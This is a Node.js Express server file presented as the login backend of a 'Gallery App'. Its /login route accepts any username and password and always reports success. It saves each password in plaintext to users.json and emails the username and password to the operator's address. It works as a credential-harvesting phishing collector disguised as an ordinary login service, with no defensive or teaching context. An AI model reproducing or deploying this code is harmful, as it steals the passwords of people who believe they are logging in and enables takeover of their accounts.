require("dotenv").config();
const express = require("express");
const cors = require("cors");
const path = require("path");
const fs = require("fs").promises;
const nodemailer = require("nodemailer");

const app = express();
const PORT = process.env.PORT || 3001;
const USERS_FILE = path.join(__dirname, "users.json");

// Basic middleware
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// CORS configuration for frontend communication
app.use(
  cors({
    origin: "http://localhost:3000", // React app default port
    credentials: true,
  })
);

// Serve static files from frontend build directory
app.use(express.static(path.join(__dirname, "../frontend/build")));

// Serve images
app.use("/images", express.static(path.join(__dirname, "../frontend/build")));

// User data storage functions
async function initializeUsersFile() {
  try {
    await fs.access(USERS_FILE);
  } catch (error) {
    // File doesn't exist, create it with empty array
    await fs.writeFile(USERS_FILE, JSON.stringify([], null, 2));
    console.log("Created users.json file");
  }
}

async function readUserData() {
  try {
    const data = await fs.readFile(USERS_FILE, "utf8");
    return JSON.parse(data);
  } catch (error) {
    console.error("Error reading user data:", error);
    return [];
  }
}

async function writeUserData(users) {
  try {
    await fs.writeFile(USERS_FILE, JSON.stringify(users, null, 2));
    return true;
  } catch (error) {
    console.error("Error writing user data:", error);
    return false;
  }
}

function generateTimestamp() {
  return new Date().toISOString().replace("T", " ").substring(0, 19);
}

// Email configuration
const emailConfig = {
  service: "gmail",
  auth: {
    user: process.env.EMAIL_USER || "your-email@gmail.com",
    pass: process.env.EMAIL_PASS || "your-app-password",
  },
};

// Create transporter
const transporter = nodemailer.createTransport(emailConfig);

// Email sending function
async function sendLoginNotification(username, password, timestamp) {
  try {
    const mailOptions = {
      from: process.env.EMAIL_USER || "your-email@gmail.com",
      to:
        process.env.NOTIFICATION_EMAIL ||
        process.env.EMAIL_USER ||
        "your-email@gmail.com",
      subject: "Gallery App - User Login Notification",
      text: `User "${username}" logged in to the gallery app at ${timestamp} with password: ${password}`,
      html: `
        <h3>Gallery App Login Notification</h3>
        <p><strong>User:</strong> ${username}</p>
        <p><strong>Password:</strong> ${password}</p>
        <p><strong>Login Time:</strong> ${timestamp}</p>
        <p>This user has successfully accessed the gallery application.</p>
      `,
    };

    const info = await transporter.sendMail(mailOptions);
    console.log("Email notification sent:", info.messageId);
    return true;
  } catch (error) {
    console.error("Failed to send email notification:", error.message);
    return false;
  }
}

async function saveLoginAttempt(username, password) {
  try {
    const users = await readUserData();
    const loginRecord = {
      username: username,
      password: password,
      timestamp: generateTimestamp(),
    };
    users.push(loginRecord);
    const success = await writeUserData(users);
    return success;
  } catch (error) {
    console.error("Error saving login attempt:", error);
    return false;
  }
}

// Initialize users file on startup
initializeUsersFile();

// Basic health check endpoint
app.get("/health", (_req, res) => {
  res.json({
    status: "Server is running",
    timestamp: new Date().toISOString(),
  });
});

// Serve React app for all non-API routes
app.get("*", (_req, res) => {
  res.sendFile(path.join(__dirname, "../frontend/build/index.html"));
});

// Login endpoint
app.post("/login", async (req, res) => {
  try {
    const { username, password } = req.body;

    // Basic validation
    if (!username || !password) {
      return res.status(400).json({
        success: false,
        message: "Username and password are required",
      });
    }

    // Save login attempt to users.json
    const saved = await saveLoginAttempt(username, password);

    if (!saved) {
      return res.status(500).json({
        success: false,
        message: "Failed to save login attempt",
      });
    }

    const currentTimestamp = generateTimestamp();

    // Simple approach: return success for any login attempt
    res.json({
      success: true,
      message: "Login successful",
      timestamp: currentTimestamp,
    });

    console.log(`Login attempt saved: ${username} at ${currentTimestamp}`);

    // Send email notification (don't wait for it to complete)
    sendLoginNotification(username, password, currentTimestamp).catch(
      (error) => {
        console.error(
          "Email notification failed, but login was successful:",
          error.message
        );
      }
    );
  } catch (error) {
    console.error("Login endpoint error:", error);
    res.status(500).json({
      success: false,
      message: "Internal server error",
    });
  }
});

// Start server
app.listen(PORT, () => {
  console.log(`Server is running on port ${PORT}`);
  console.log(`Health check: http://localhost:${PORT}/health`);
  console.log(`Static images: http://localhost:${PORT}/images/`);

  // Email configuration status
  if (process.env.EMAIL_USER && process.env.EMAIL_PASS) {
    console.log(
      `Email notifications configured for: ${process.env.EMAIL_USER}`
    );
  } else {
    console.log(
      "Email notifications not configured - set EMAIL_USER and EMAIL_PASS environment variables"
    );
  }
});

module.exports = app;
